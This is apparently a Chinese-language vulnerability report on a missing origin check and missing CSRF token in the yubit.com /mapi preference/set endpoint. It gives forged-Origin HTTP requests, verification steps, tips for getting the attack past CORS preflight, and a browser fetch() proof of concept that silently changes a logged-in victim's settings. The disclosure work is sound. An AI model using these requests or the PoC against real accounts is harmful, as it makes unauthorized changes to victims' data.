# yubit /mapi 认证写接口 preference/set 无来源校验、无 CSRF token

## 前置
- 受害者已登录：浏览器持有 `Domain=.yubit.com` 的 `auth_token` Cookie（SameSite=Lax、HttpOnly）。
- 验证者自持任意有效账号（自助注册即可）用于取得 auth_token。
- 利用侧前提：能在任一 `*.yubit.com` 子域执行脚本（HTML 注入/输出编码缺陷/子域接管）。**跨站 evil.example 不成立**，因为 Lax Cookie 不会随跨站 POST 发送。
- 目标在 Akamai/EdgeOne 后；本机有代理时用 `trust_env=False` / `--noproxy '*'`，必要时 `--resolve` 钉回源。

## 1) 合法会话基线
```http
POST /mapi/user/private/v1/preference/set HTTP/1.1
Host: www.yubit.com
Content-Type: application/json
Cookie: auth_token=<victim token>

{"upsert_keys":{"zzq2614_base":"v0"}}
```
→ `HTTP 200 {"code":0,"data":null,"message":"success"}`

无 Cookie 对照：
→ `HTTP 200 {"code":26200007,"message":"auth verify fail"}`（接口确实要认证）

## 2) 伪造来源 + 简单请求
```http
POST /mapi/user/private/v1/preference/set HTTP/1.1
Host: www.yubit.com
Content-Type: text/plain
Origin: https://evil.example
Referer: https://evil.example/
Cookie: auth_token=<victim token>

{"upsert_keys":{"zzq2614_evil":"v2"}}
```
→ `HTTP 200 {"code":0,"data":null,"message":"success"}`

同时成立的其他变体：`Origin: null`、Origin+Referer 全缺、只伪造 Referer、仅保留最小头（Host/Content-Type/Origin/Cookie/UA）。都返回 code=0。

## 3) 必须回查（否则只是"返回 200"）
```http
POST /mapi/user/private/v1/preference/get HTTP/1.1
Host: www.yubit.com
Content-Type: application/json
Cookie: auth_token=<victim token>

{"preference_keys":["zzq2614_evil","zzq2614_min","zzq2614_null","zzq2614_none","zzq2614_ref"]}
```
→ `200 {"code":0,"data":{"preferences":{"zzq2614_evil":"v2","zzq2614_min":"v9",...}}}`

## 4) 阴性对照（证明不是"统一放行"）
```http
POST ... Content-Type: application/x-www-form-urlencoded
upsert_keys[zzq2614_form]=v7
```
→ `200 {"code":20000101,"message":"params error!"}`，不落库。说明服务端只解析 JSON 文本，text/plain 承载 JSON 才有效。

## 浏览器侧 PoC（需在 *.yubit.com 页面内执行）
```html
<script>
fetch('https://www.yubit.com/mapi/user/private/v1/preference/set', {
  method: 'POST',
  mode: 'no-cors',        // 只求写入，不读响应
  credentials: 'include', // 同站子域会带上 auth_token
  headers: {'Content-Type': 'text/plain'}, // 简单请求，不触发预检
  body: JSON.stringify({upsert_keys: {pwned_by_csrf: '1'}})
});
</script>
```
`text/plain` + 无自定义头 = CORS 简单请求，不预检；服务端不校验 Origin/Referer，写入照常生效。

## 失败原因
1. 从 evil.example 打开时 Cookie 不发送（SameSite=Lax）——必须同站子域。
2. 用了 `Content-Type: application/json` 或加了自定义头 → 触发预检，被浏览器拦在跨源；用 `text/plain`。
3. 只看到 `code=0` 就下结论 → 必须 preference/get 回查。
4. 用 form-urlencoded 体 → `params error!`，误判"无漏洞"。
5. auth_token 失效 → `auth verify fail`，换一个新鲜会话。

## 影响
任一 `*.yubit.com` 子域脚本执行即可静默改写受害者偏好（同一 `/mapi` 写面板大概率同构），本步骤未找到该注入点，属链上前提。危害定 low。